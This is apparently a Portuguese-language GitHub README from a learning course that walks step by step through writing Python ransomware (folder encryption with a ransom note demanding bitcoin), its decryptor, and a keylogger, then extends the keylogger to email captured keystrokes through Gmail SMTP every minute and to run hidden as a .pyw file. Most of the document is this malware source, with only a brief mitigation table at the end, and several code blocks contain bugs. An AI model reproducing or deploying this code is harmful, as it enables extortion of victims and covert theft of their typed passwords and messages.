# Ransoware e Keylogger

Documentação de como é por trás de um malware, será descrito como é construido e configurado os malwares: **Ransoware** e **Keylogger**.

>[!important]
   ⚠️ **Tudo que será demonstrado aqui, será feito em um local controlado e seguro!**

# 👾 Ransoware
>[!note]
O ransoware ele é um tipo de malware que criptografa os arquivos da vitima, tendo como único jeito de descriptografar é pagando em BTC, logo depois do pagamento eles darão a chave para descriptografar.

>**Mas como ele faz isso?** </br>
O ransoware é um código malicioso que criptografa os dados ou sistemas ao um todo, dentro há instruções que gera e salva uma senha, que busca os arquivos e que criptografa os arquivos.

 **Com isso, vamos praticar!** 🎮
 
 Antes será criado uma pasta onde havera dois arquivos para ser nossas vitima.
 
 <img width="179" height="133" alt="ranso" src="https://github.com/user-attachments/assets/d15c5895-b7c1-41d2-9470-c17bab0c69c0" />
 
```ruby
#Será importado bibliotecas especificas como a cryptography.fernet e a os.
from cryptography.fernet import Fernet
import os

#Criaremos as instruções que vai gerar a chave.
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#Proxima instrução será a que ira carregar a chave gerada.
def carregar_chave():
    return open("chave.key", "rb").read()

#Proxima instrução será a de criptografia dos arquivos.
def criptografar_arquivos(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#Proxima instrução sera a qual o malware ira encontrar os arquivos.
def encontrar_arquivos(diretorio):
    list = []
    for raiz, _, arquivos in os.walk(diretorio):
       for name in arquivos:
           caminho = os.path.join(raiz, name)
           if name != "ranso.py" and not name.endswith(".key"):
                list.append(caminho)
    return list

#Proxima instrução e a que vai mostrar a mensagem para a vitima.
def criar_mensagem_resgate():
    with open("Leia.txt", "w") as file:
         f.write("Seus arquivos foram criptografados!\n")
         f.write("Para ter seus arquivos de volta mande 2 BTC, mande para Mrs.")
         f.write("Seguindo esses passos a passos você tera seus dados de volta!")

#Instrução final será a ordenação das outras instruções.
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("Files_victim")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado!")
if __name__=="__main__":
      main()
````
**Com tudo pronto basta executa-lo.** </br>
No VS Code você pode executar via terminal na própria IDE digitando `python` depois o arquivo ou aperta em um botão de run.

+ Quando executado mostrara á mensagem de sucesso e ira gerar a chave e criptografar os arquivos do `Files_victim`.

**Vamos agora descriptografar os arquivos.**
````ruby
#Sera usado a biblioteca cryptography.fernet e a os
from cryptography.fernet import Fernet
import os

#Sera carregado a chave gerada no ransoware
def carregar_chave():
    return open("chave.key", "rb").read()

#Instruçao de descriptografia
def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
         dados = file.read()
         dados_descriptografados = f.decrypt(dados)
    with open (arquivo, "wb") as file:
        file.write(dados_descriptografados)

#Usaremos o mesma instruçao para encontrar arquivos do ransoware.
def encontar_arquivos(diretorio):
    lista = []
    for raiz, _,arquivos in os.walk(diretorio):
        for name in arquivos:
            caminho = os.path.join(raiz, name)
            if name != "ranso.py" and not name.endswith(".key"):
    return lista

#Instruçoes de ordem do codigo
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("Files_victim")
     for arquivo in arquivos:
         descriptografar_arquivo(arqivo, chave)
         print("Descriptado")
if __name__=="__main__":
    main()
````
É só executa que os arquivos serão descriptografados

🎉 E conseguimos, visualizamos como funciona o malware **Ransoware** e como descriptografa os arquivos criptografados por ele.


# ⌨ Keylogger
>[!note]
 O keylogger é um malware que captura tudo que é digitado pelas teclas, ele fica em 2° plano invisivel coletando tudo oquê é digitado e passa tudo para um arquivo `.txt` que é mandado depois para o atacante.

**Com isso vamos praticar e entender como funciona**
````ruby

#Sera importado a biblioteca pynput e a função keyboard.
from pynput import keyboard

#Iremos ignorar algumas teclas para não ficar poluido.
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write("[ ESC ")
            elif key in IGNORAR:
                 pass
            else:
                 f.write(f"{key}")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
````
Agora é só executar que ele começa a pegar tudo que é digitado e aloca ao um arquivo `.txt`. </br>
* ele ficara em 2° plano, mas ele fica exposto, para deixa-lo furtivo basta modificar o nome do codigo fonte colocando `w` se for windows.
<img width="94" height="26" alt="dssss" src="https://github.com/user-attachments/assets/cbd642a3-3092-4d8d-a4db-fc1daaa1bd8e" />

Com isso temos o keylogger feito e furtiivo, por enquanto ele capta e manda de forma não remota, configuraremos ele para mandar remotamente. 


**Fazeremos o keylogger captar e mandar remotamente o conteudo.**
> - Fazeremos uma conta teste, que será o local de entrega. </br>
> * Depois pegaremos uma chave no `https://myacount.google.com/applications.passwords.` </br>
> + Depois criar uma chave para a aplicaçao do python.

````ruby
#Sera importado á biblioteca pynput, a smtplib, a email.mime.text e a threading, sera utilizado as funções keyboard, a MIMEText e a Timer.
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log =""

#Config do local remote
EMAIL_ORIGEM = "Biscoitocomsuco@gmail.com"
EMAIL_DESTINO = "Biscoitocomsuco@gmail.com" #Pode-se colocar outro email também.
SENHA_EMAIL = "xxxx xxxx xxxx xxxx"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        
    try:
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print("Failed in send", e)
        
    log = ""
    
    #Cronometro de envio.
    Timer(60, enviar_email).start()

#Teclas.    
def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.tab:
            log += "\t"
        elif keyboard.Key.backspace:
            log += "[<]"
            
        else:
            pass #Essa funçao ira ignorar outras teclas como: ctrl, shift entre outras.
        
#Start do keylogger e do envio remoto autom.
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
````    

Com tudo pronto é só executar o código e esperar o e-mail com as coisas capturadas.

# 🔒 Protection
Que massa e perigoso isso que foi mostrado, esses malwares são executados no cotidiano sem ninguém saber, muitas pessoas caem por descuido. </br> Mostrarei agora formas de mitigar com as chances de cair nesses malwares. </br>

| Meios | Porque |
| ---- | ---- |  
| 1.2FA | Ajuda na segurança da conta, caso consigam entra terá uma 2° barreira. |
| 2.Firewall | Configurado da forma certa ele barra indivíduos maliciosos. |
| 3.Antivirus | Detecta e tira alguns malwares dentre eles o ransoware. |
| 4.Concientização | Enfatizar informações sobre cuidados que as pessoas deve ter na internet e um ótimo ponto na segurança digital. |
| 5.Manitoramento nas aplicações | Verificar comportamentos que tenha um padrão duvidoso também é um bom ponto. |
| 6.Ferramentas isoladas | Usar softwares como VMs ou Sandbox para a verificar documentos, arquivos, etc é essencial para não comprometer a empresa ou seu PC. | 


# ⚙ Ferramentas utilizadas. 

* IDE [VS Code](https://code.visualstudio.com/download)
- Linguagem de programação [Python](https://www.python.org/)

# 📈 Créditos

* Plataforma de aprendizagem [DIO](https://www.dio.me/)


                   

